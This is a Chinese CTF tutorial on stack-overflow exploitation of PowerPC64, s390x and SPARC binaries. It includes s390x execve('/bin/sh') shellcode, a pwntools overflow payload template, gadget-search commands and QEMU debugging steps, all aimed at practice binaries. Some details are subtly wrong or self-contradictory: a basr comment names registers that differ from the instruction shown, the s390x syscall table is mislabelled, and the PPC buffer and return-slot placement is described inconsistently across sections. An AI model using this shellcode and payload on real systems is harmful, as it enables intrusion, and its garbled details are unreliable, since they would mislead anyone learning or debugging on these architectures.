---
title: "CTF Pwn - PowerPC、s390x 与 SPARC：非 x86 架构利用"
categories: ["pwn"]
topics:
  - "大端与小端的分歧"
  - "PowerPC 的 LR/CTR 与栈帧"
  - "s390x 的指令长度与 ABI"
  - "SPARC 的寄存器窗口"
signals:
  - "附件是 ELF 但 file 显示 PowerPC/s390/SPARC"
  - "字节序为大端，字符串与立即数显示错位"
  - "调用约定寄存器陌生（r1/r15 或 g1/o0）"
  - "题目要求写出 ROP 或 shellcode"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - PowerPC、s390x 与 SPARC：非 x86 架构利用

> **适用版本**：PowerPC64 ELFv1（传统大端 ppc64）与 ELFv2（ppc64le 与新工具链）、s390x（z196 及以上，Linux 5.10+）、SPARC V8/V9（32/64 位大端）；pwntools 4.11+、binutils 2.38+、QEMU 7.2+、gdb-multiarch 12+。各函数的保存槽偏移随编译器与帧大小变化，具体数值需实测
> **最后更新**：2026-12-10
> **覆盖**：三种架构的 ABI 与调用约定、返回地址保存位置、可用 gadget 类型、shellcode 编写与大端端序处理、QEMU 用户态调试
> **参考**：PowerPC 64-bit ELF ABI 增补、OpenPOWER ELFv2 ABI、IBM s390x ELF ABI、SPARC V8 手册、QEMU user-mode 文档、pwntools 文档

**与既有文章的分工**：多架构通用的探测顺序、交叉工具链与 QEMU 选型、`checksec` 结果解读放在 `pwn-arch-platform.md`；本文只写 PPC/s390x/SPARC 三种 ABI 的寄存器语义、返回地址落点与 gadget 形态差异，不重复通用方法论。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先确认架构与端序，再判断返回地址到底存在哪，最后才谈 ROP。三条线索里任何一条对不上，后面的偏移与 gadget 全部作废。

**信号一：`file` 报出陌生的机器名。** 输出里出现 `PowerPC`、`IBM S/390`、`SPARC` 而不是 `x86-64`，说明整条工具链都换了；`readelf -h` 的 `Machine`、`Class`、`Data` 进一步给出 32/64 位与大小端。先确认手里有没有对应的交叉工具链和 QEMU，否则连调试环境都起不来。

**信号二：`readelf -h` 的 `Data` 是 `2's complement, big endian`。** 大端影响的不只是地址：立即数、`.rodata` 里的多字节常量、`gdb` 里的内存显示都会“错位”成反的字节序。字符串本身不受影响（逐字节存储），但 `p64`/`u64` 默认小端，忘了改就会打出字节倒序的地址。

**信号三：反汇编里的寄存器名不在熟悉的集合里。** PPC 的 `r1`/`r2`/`lr`、s390x 的 `%r15`/`%r14`、SPARC 的 `%o7`/`%i7`，都指向“返回地址不在栈上”这件事。看到 `stdu r1,-N(r1)` 或 `stmg %r14,%r15,112(%r15)` 这类序言，就说明返回地址被写进了调用者帧或寄存器保存区，不是教科书里的 `[rbp+8]`。

**信号四：`checksec` 显示 NX 关闭或题目明说要 shellcode。** 非 x86 架构的 shellcode 极少有现成模板：pwntools 的 shellcraft 只有 aarch64/amd64/arm/i386/mips/riscv64/thumb 七套，PPC、s390x、SPARC 都得手写汇编。要写就先把端序、`svc`/`ta` 的调用号与寄存器约定抄准。

**信号五：二进制是静态链接、没有 `INTERP`。** `readelf -l ./pwn | grep -i interp` 为空、`ldd` 报 `not a dynamic executable`，意味着没有 libc 符号可 `ret2libc`，也没有 `system` 可调。利用只能靠二进制自带的函数、syscall wrapper，或者手写系统调用链。

Triage 决策（按序命中即停）：
1. `readelf -h` 确认 `Class`/`Data`/`Machine`：PPC64 再看 `Flags` 是 `abiv1` 还是 `abiv2`。
2. 跟着序言找“保存槽”：PPC 看 `16(r1)`、s390x 看 `112(%r15)`、SPARC 看 `%i7` 是否落栈。
3. `checksec` 定路线：NX 关闭且有可写可执行栈优先 shellcode，否则 ROP/ret2text。
4. 静态链接且无 libc：先找二进制内的 syscall wrapper 或 `execve` 现成调用点。
5. 以上都成立才开 QEMU 起服务，先打通本地再谈远程。

## 核心知识点

### 1. PowerPC64 的 ELFv1/ELFv2 与调用约定

ELFv1（传统大端 ppc64）里函数符号指向 `.opd` 段中的描述符：`+0` 入口地址、`+8` TOC 基址、`+16` 环境指针，调用者先从描述符装载 `r12` 与 `r2`；ELFv2（ppc64le 及新工具链）取消描述符，函数指针就是代码地址，由被调用函数的 global entry 用 `r12` 自举 TOC（`addis r2,r12,.TOC.-func@ha` + `addi r2,r2,.TOC.-func@l`），`func+8` 的 local entry 跳过自举、沿用调用者的 `r2`。帧的最小尺寸随之从 112 字节降到 32 字节，`readelf -h` 的 `Flags` 会显示 `abiv1`/`abiv2`，这是最快的判别方式。

调用约定：整型与指针参数放 `r3-r10`（最多 8 个），返回值在 `r3`（128 位返回值用 `r3:r4`）；`r1` 是 SP、`r2` 是 TOC、`r13` 是 TLS，`r14-r31` 非易失，`r0`、`r3-r12` 易失。`LR` 与 `CTR` 都是特殊寄存器而非 GPR，只能 `mflr/mtlr`、`mfctr/mtctr` 访问——别把 PPC 的 LR 当成 ARM 的 `r14`。序言固定是 `stdu r1,-N(r1)` 加 `mflr r0; std r0,16(r1)`，返回是 `ld r0,16(r1); mtlr r0; blr`。

```
foo:
    stdu    r1,-112(r1)       # 分配帧，同时把旧 SP 写成 back chain
    mflr    r0
    std     r0,16(r1)         # LR 存进 linkage area 的 16(r1)
    bl      bar               # 直接调用，LR <- 返回地址
    ld      r0,16(r1)
    mtlr    r0
    addi    r1,r1,112
    blr                       # 跳到 LR
```

失败分支：把 `16(r1)` 当成返回地址直接覆盖——PPC 的缓冲区在 `48(r1)` 以上，向上溢出先穿过参数保存区，只有把 `40(r1)` 的 TOC 槽和调用者帧一起踩穿，才会碰到真正的返回地址。

### 2. PPC 的利用素材：bctrl、LR 保存点与 TOC 劫持

`bctrl` 是“跳 CTR 并把下一条地址写进 LR”，配 `mtctr rX` 就是一条间接调用；ELFv1 的 PLT stub 本身就是 `ld r12,0(desc); ld r2,8(desc); mtctr r12; bctrl`，所以这四条尾巴都能当“用伪描述符调用任意函数”的 gadget，一次同时控制入口地址与 TOC。`mflr r0; std r0,16(r1)` 则是每个非叶子函数的固定动作，写进的是本帧的返回地址槽。

但局部缓冲区在 `48(r1)` 以上，向上溢出先踩参数保存区，再踩调用者帧的 `16(r1_caller)`；`40(r1)` 的 TOC 保存槽被改只会让函数返回后访问全局时崩，不改变控制流。TOC 劫持是另一条路线：PIC 代码的全局访问都是 `ld rX,off(r2)`，让 `r2` 指向伪造 TOC，`stdout`、GOT 项、全局函数指针就都变成攻击者可控的值。

```
# ELFv1 的 PLT stub：现成的“伪描述符调用”gadget
    ld     r12,0(r3)      # 描述符 +0：入口地址
    ld     r2,8(r3)       # 描述符 +8：TOC 基址
    mtctr  r12
    bctrl                 # CTR <- r12，LR <- 下一条
# 函数尾声；16(r1) 已被溢出改写时
    ld     r0,16(r1)
    mtlr   r0
    blr                   # 直接跳到攻击者地址
```

失败分支：想用 `elf.sym['main']` 当函数指针——ELFv1 下这个符号值是 `.opd` 描述符地址，写进链里会跳进数据段；改成先解引用描述符首 8 字节，或直接跳到 `+16` 之后的真实入口。

### 3. s390x：可变长指令与“返回地址在寄存器里”的 ABI

s390x 是 64 位大端，指令长度 2/4/6 字节、按 2 字节对齐，长度由首字节最高两位编码（`00`=2、`01`/`10`=4、`11`=6）；手工“按 4 字节切”的 gadget 必然错位，反汇编必须跟着真实边界走。调用约定：整型参数 `%r2-%r6`（5 个），返回 `%r2`；`%r15` 是 SP，`%r14` 是返回地址——LR 在寄存器里而不是栈上，所以“覆盖返回地址”实际是覆盖调用者帧里保存 `%r14` 的那个槽。`%r13` 常被编译器用作 GOT/字面池指针，`%r11` 常作帧指针，`%r0-%r5` 易失、`%r6-%r13` 非易失。

序言是 `stmg %r14,%r15,112(%r15)` 后 `aghi %r15,-160`：保存动作发生在下移 SP 之前，因此 LR 落在调用者帧的 112、旧 SP 落在 120，返回时按 frame 大小回算 `lmg` 的偏移。间接调用常见 `basr %r14,%r15`——把下一条地址存进 `%r14` 并跳到 `%r15` 指向处，控制住 `%r15` 就等于控制流。

```
# 序言：先把 LR 存进调用者帧的 112/120 槽，再下移 %r15
stmg  %r14,%r15,112(%r15)
aghi  %r15,-160
# 尾声：按实际 frame 大小回算
lmg   %r14,%r15,272(%r15)   # 112 + 160
br    %r14
# 间接调用：basr 把下一条地址存进 r1，再跳到 r2 指向处
basr  %r14,%r15
```

失败分支：按 x86 习惯去栈上找返回地址——`%r14` 只在下移 SP 前被存进调用者的 112 槽，偏移算错 160 就会打到 `%r11`/局部变量上，现象是“偏移正确却毫无效果”。

### 4. s390x 的 gadget、大端立即数与 pwntools

s390x 没有 x86 那种密集的 `pop` gadget，寄存器操作以 `lgr`（64 位搬移）、`lghi`/`aghi`（立即数加减）、`llilf`/`iihf`（拼 32 位常量）、`lg`/`stg`（64 位访存）、`larl`（PC 相对取址）为主；链的形态是“把栈上的值搬进 `%r2-%r6`，再 `br %r14` 或 `basr %r14,%r15` 跳下一格”。

立即数按大端编码：`lghi %r3,0` 是 `a7 39 00 00`，`aghi %r5,-1` 是 `a7 5a ff ff`（高位字节在前、负数补码）；`lgr %r2,%r3` 是 `b9 04 00 23`，寄存器号在低半字节。系统调用 `svc 0`（`0a 00`）的号在 `%r1`、参数在 `%r2-%r7`、返回值在 `%r2`，且 s390x 走 generic 编号表：`read=3, write=4, open=5, close=6, execve=11, mprotect=125, openat=257`。

pwntools 侧：`context.arch='s390x'` 在部分版本里能顺带设上位宽与端序（以本地实测为准），但 4.15 的 shellcraft 只有 aarch64/amd64/arm/i386/mips/riscv64/thumb 七套模板，没有 s390x——shellcode 得手写汇编，交叉 `as` 汇编后 `objcopy -O binary` 抽 `.text`，或者直接用 `p64(x, endian='big')` 拼字节。

```
    larl  %r2, binsh     # PC 相对取串地址（6 字节指令）
    lghi  %r3, 0         # a7 39 00 00
    lghi  %r4, 0
    lghi  %r1, 11        # __NR_execve，generic 编号
    svc   0              # 0a 00
binsh: .asciz "/bin/sh"
# 常量对照：aghi %r5,-1 => a7 5a ff ff；lgr %r2,%r3 => b9 04 00 23
```

失败分支：把 `%r1` 的调用号或地址按小端写进去——`svc` 会带着错的号返回 `-ENOSYS`，表现出来是“shellcode 执行了但什么都没发生”。

### 5. SPARC：寄存器窗口、save/restore 与延迟槽

SPARC 的通用寄存器是窗口化的：`%g0-%g7` 全局（`%g0` 恒为零）、`%o0-%o7` 输出、`%l0-%l7` 局部、`%i0-%i7` 输入。`save` 让窗口指针 CWP 减一，调用者的 `%o0-%o7` 变成被调用者的 `%i0-%i7`，`restore` 反向旋转；`%o6`/`%i6` 是各自的 SP，`%o7` 保存 `call` 的返回地址，进入被调用者后就是 `%i7`。

`call func` 把 call 指令自身的地址写进 `%o7`，所以返回目标是 `%o7+8`（`call` 占 4 字节，中间还有一个延迟槽），`retl` 就是 `jmp %o7+8`、`ret` 是 `jmp %i7+8`。所有分支与跳转都有延迟槽：`jmp` 后面那 4 字节一定先执行，ROP 链上每格跳转后都要补一个 `nop` 或有效 gadget，否则整条链错位一格。

叶子函数可能根本不把 `%i7` 落栈，此时栈溢出改不到返回地址，得改打函数指针或活跃的 `%o7`。系统调用是 `ta 0x6d`（十进制 109），号在 `%g1`、参数 `%o0-%o5`、返回值 `%o0`；SPARC 沿用 SunOS 编号，`execve=59`、`mprotect=74`、`mmap=71`，别照抄 generic 表的 11/125。

```
caller: save  %sp,-96,%sp   # caller 的 %o0-%o7 成为 callee 的 %i0-%i7
        call  func          # %o7 <- 本条 call 指令的地址
        nop                 # 延迟槽，无论如何都会执行
        ret                 # = jmp %i7+8
        restore             # 旋转回上一窗口
leaf:   jmp   %o7+8         # 叶子函数不落栈，直接用 %o7 返回
        nop
```

失败分支：链上漏掉延迟槽——`jmp` 的下一格会先执行，返回地址落到错位一格的位置，现象是“明明地址都对却一落地就崩”。

### 6. 通用战术：端序、静态链接、QEMU 与中介函数

端序：`context.binary = ELF('./pwn')` 会从 ELF 头读出大端并覆盖 `context.endian`，但若在设置它之前就打包，默认仍是小端；稳妥写法是显式 `context.endian='big'`，或每次 `p64(addr, endian='big')`（`endian` 是合法关键字别名，等价于 `endianness=`）。字符串本身不受端序影响，`"/bin/sh"` 逐字节存储，别把 `strings` 看到的变化当成端序问题。

静态链接：交叉工具链加 `-static` 的产物没有 `INTERP`，QEMU 不传 `-L` 也能跑，但没有 libc 符号、没有 `system` 可调、GOT 全固化；要么在二进制里找现成的 `read`/`execve` wrapper，要么走 `svc`/`ta` 系统调用链。

QEMU 加 `gdb-multiarch`：`qemu-ppc64`、`qemu-s390x`、`qemu-sparc64` 都支持 `-g <port>` 起 gdbserver、`-L <sysroot>` 指定库前缀，`QEMU_STRACE=1` 把每个 syscall 打出来。找不到 gadget 时别硬凑，找二进制里现成的“设参数 + 间接调用”中介函数（PPC 的 PLT stub、s390x 的 `basr` trampoline、SPARC 的 `call` wrapper），作用等价于 x86_64 的 `ret2csu`。

```
# 端序：p64 的关键字就是 endian，context 属性是 context.endian
# context.binary = ELF('./pwn'); context.endian = 'big'
qemu-ppc64 -L /usr/powerpc64-linux-gnu -g 1234 ./pwn
gdb-multiarch ./pwn -ex 'set architecture powerpc:common64' -ex 'target remote :1234'
QEMU_STRACE=1 qemu-sparc64 -L /usr/sparc64-linux-gnu ./pwn
```

失败分支：gdb 连上却看到无意义的栈帧——忘了 `set architecture`，gdb 按宿主 x86 解释 `r1`/`%o6`；按 `powerpc:common64`/`s390:64-bit`/`sparc:v9` 显式指定即可。

## 攻击链与解题流程

### Step 1：确认架构、位宽与字节序
**目的**：拿到 `Class`/`Data`/`Machine`，确定 PPC64 是 ELFv1 还是 ELFv2、SPARC 是 V8 还是 V9。
**命令**：`file ./pwn`；`readelf -h ./pwn`；PPC64 看 `Flags` 里有没有 `abiv2`；`readelf -A ./pwn` 看架构属性。
**失败分支**：`file` 只写 `PowerPC` 不写 `64-bit`——是 32 位 ppc，调用约定相近但帧布局不同，换 32 位资料。

### Step 2：实测“保存槽”而不是想当然的栈上返回地址
**目的**：用 cyclic 落点确认覆盖到的是哪一层帧的哪个槽。
**命令**：`cyclic 300` 喂入后看崩溃现场：PPC 用 `x/gx $r1` 沿 back chain 走一层；s390x 看 `%r14` 与 `$r15+112`；SPARC 看 `%i7` 是否被落栈。
**失败分支**：崩溃地址不在 cyclic 里——覆盖到 canary、保存寄存器或 back chain；叶子函数不落 `%i7` 时改打函数指针。

### Step 3：按 NX、RELRO、静态链接定路线
**目的**：在 ret2text、ROP、shellcode 三条路里选一条，别把时间耗在不可行的方向。
**命令**：`checksec --file=./pwn`；`readelf -l ./pwn | grep -i interp`；PPC 搜 `bctrl`，s390x 用 `objdump -d | grep -E 'basr|br %r14'`。
**失败分支**：找不到可用 gadget——转中介函数或系统调用链；NX 关闭且栈可执行时直接 shellcode，别绕 ROP。

### Step 4：在 QEMU 里打通本地
**目的**：确认偏移、端序、延迟槽与对齐全部正确，再谈远程。
**命令**：`qemu-s390x -L /usr/s390x-linux-gnu ./pwn` 起服务；pwntools 里钉死 `context.endian='big'`；SPARC 链每格后补 `nop`。
**失败分支**：打通却没有命令回显——`system` 拿到的 shell 没刷新 stdio，改 `execve` 或先 `setvbuf`；s390x 的 `svc` 无效则查 `%r1` 调用号与立即数端序。

### Step 5：把本地偏移映射到远程
**目的**：处理 libc 版本与 ASLR 差异，避免“本地通、远程挂”。
**命令**：同一连接内先泄漏再打；`ELF` 读题目给的 libc；用 `libc.sym['system']` 而不是猜偏移。
**失败分支**：第一次通、第二次挂——fork server 地址漂移或栈随机化，改为一次连接内完成泄漏加利用。

## 常见变体与绕过

- ELFv1 的 `.opd` 可写（非 RELRO 的老题）：直接改描述符里的入口与 TOC，等于任意函数指针劫持，比栈溢出稳。
- ELFv2 的 local entry（`func+8`）不重装 TOC：跳到 local entry 可沿用攻击者控制的 `r2`，一次跳转完成“TOC 劫持”。
- s390x 的 `%r13` 常指向 GOT/字面池：能改 `%r13` 就等于 PPC 里改 `r2`，全局函数指针与 `stdout` 一起沦陷。
- SPARC 深递归或大量 `save` 会触发内核窗口 spill/fill：用户态题里少见，内核题里是独立攻击面；用户态优先找非叶子函数的 `%i7` 落栈。
- Full RELRO 或 ELFv2 的 secure PLT：GOT 不可写，改打栈、`__exit_funcs`/`atexit` 链，或找 `setcontext`/`longjmp` 式上下文恢复。
- 静态链接且无 libc：复用二进制自带的 syscall wrapper 比手写 `svc` 链省事，很多网络程序里都留着 `read`/`write` 的调用点。

## 工具与脚本模板

三套交叉工具链与模拟器一次装齐，`-static` 让二进制不依赖 sysroot，`-no-pie` 方便先打通偏移再谈 PIE：

    sudo apt install gcc-powerpc64-linux-gnu gcc-s390x-linux-gnu gcc-sparc64-linux-gnu qemu-user gdb-multiarch binutils-multiarch
    powerpc64-linux-gnu-gcc -static -fno-stack-protector -no-pie -o ppc64 test.c
    s390x-linux-gnu-gcc      -static -fno-stack-protector -no-pie -o s390x test.c
    sparc64-linux-gnu-gcc    -static -fno-stack-protector -no-pie -o sparc test.c
    file ppc64 s390x sparc

`context.binary` 负责读出位宽与大端，`OFFSET` 必须用 cyclic 实测（这里只是占位），`p64(..., endian='big')` 保证地址按大端落栈：

    from pwn import *
    context.binary = elf = ELF('./pwn')
    context.endian = 'big'
    io = process(['qemu-s390x', '-L', '/usr/s390x-linux-gnu', './pwn'])
    OFFSET = 0x78                          # 到 LR 保存槽的实测偏移
    payload  = b'A' * OFFSET + p64(elf.sym['win'], endian='big')
    io.send(payload)
    io.interactive()

gadget 搜索按架构分派：PPC 直接搜 `bctrl`/`blr`，s390x 没有现成工具就 `objdump | grep`，SPARC 搜到 `jmp` 后还要人工核对延迟槽（ROPgadget 老版本会报 unsupported architecture，此时退回 objdump）：

    ROPgadget --binary ./pwn --arch ppc64 --only "bctrl|blr|mtctr|mtlr"
    s390x-linux-gnu-objdump -d ./pwn | grep -nE '\b(basr|svc|br\s+%r14)\b'
    sparc64-linux-gnu-objdump -d ./pwn | grep -nE '\b(jmp|jmpl|ret|retl|ta)\b'

## 易错点与验证

| 易错点 | 现象 | 纠正 |
| --- | --- | --- |
| 用默认小端打包地址 | 栈上地址字节倒序，`pc` 像被字节翻转 | 设 `context.endian='big'` 或 `p64(x, endian='big')` |
| 把 PPC 的 LR 当成 GPR | 找不到写入点，`mtlr` 来源不明 | LR/CTR 是 SPR，只能 `mflr/mtlr`、`mfctr/mtctr` 访问 |
| 以为缓冲区上方就是自己的 LR 槽 | 偏移算小了，返回地址根本没变 | LR 槽在本帧 `16(r1)`（缓冲区下方），向上溢出先踩调用者帧 |
| s390x 按 4 字节定长切 gadget | 地址落在指令中间，反汇编出乱码 | 指令 2/4/6 字节变长，按 `objdump` 的真实边界取地址 |
| SPARC 忘记延迟槽 | 跳转落地即崩，链整体错位一格 | 每个 `jmp`/`call`/`ret` 后补 `nop` 或有效 gadget |
| 照抄 x86 的系统调用号 | `svc`/`ta` 返回 `-ENOSYS` | s390x 用 generic 表（`execve=11`），SPARC 用 SunOS 编号（`execve=59`） |

## 进阶方向

- 读 OpenPOWER ELFv2 规范里 global entry/local entry 与 `r12` 自举的细节，构造不依赖 TOC 的纯 ROP 链。
- 从 core dump 自动还原 s390x 的 `stmg/lmg` 保存区与 back chain，判定“哪一层帧被踩穿”。
- 研究 SPARC 寄存器窗口的 spill/fill trap：这是 SPARC 内核题独有的攻击面，用户态题极少见。
- 用 QEMU user-mode 加 AFL++ 做非 x86 覆盖率 fuzzing，批量找 PPC/s390x 的栈溢出。
- 把三种架构的系统调用链抽成 pwntools ROP 模板（s390x/SPARC 目前基本空白），顺带吃透 ABI。

## 参考来源

1. [64-bit PowerPC ELF ABI Supplement](https://refspecs.linuxfoundation.org/ELF/ppc64/PPC-elf64abi.html) — 访问于 2026-12-10
2. [OpenPOWER 64-Bit ELF V2 ABI 规范仓库](https://github.com/OpenPOWERFoundation/ELFv2-ABI) — 访问于 2026-12-10
3. [IBM s390x ELF ABI 增补（PDF）](https://ibm.github.io/s390x-abi/lzsabi_s390x.pdf) — 访问于 2026-12-10
4. [Oracle SPARC Assembly Language Reference Manual（含 SPARC ABI 章节）](https://docs.oracle.com/cd/E26502_01/html/E28387/) — 访问于 2026-12-10
5. [QEMU User space emulator 文档](https://www.qemu.org/docs/master/user/main.html) — 访问于 2026-12-10
6. [pwntools packing 文档（endian 参数）](https://docs.pwntools.com/en/stable/util/packing.html) — 访问于 2026-12-10
